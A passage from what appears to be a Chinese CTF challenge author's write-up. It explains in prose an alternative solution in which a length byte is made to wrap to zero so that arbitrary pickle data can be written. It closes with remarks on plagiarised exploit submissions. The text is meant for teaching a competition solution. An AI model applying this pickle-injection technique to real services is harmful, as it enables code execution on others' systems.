经常打 pwn 的师傅们肯定会想到 `(0xfe + 1) % 0xff = 0` 这个漏洞：如果我们输入一个长度为 0xfe 的 name，然后在 `index=12` 的下标对数据 +1 ，那么这个`B`对应的长度`\xfe`就成了`\x0`，从这之后开始就可以任意写pickle数据了，之后的思路和上述解法是一样的

两个解法的区别其实就是`\xB + 1 = \xC` 和 `(0xfe + 1) % 0xff = 0`的区别（还有 index=11 和 index=12 的区别），其他的思路都是一样的

## 后话

第一次给这么大的赛事出题，感慨颇多，也希望今后能出更多高质量的赛题🤣

 在审核 WP 的时候，还是发现了部分 exp 有 99% 的相似度，所以还是希望各位师傅们能多加注意，不要再去 py 咯！说什么都是 AI 生成的，给不出聊天历史，还在嘴硬！
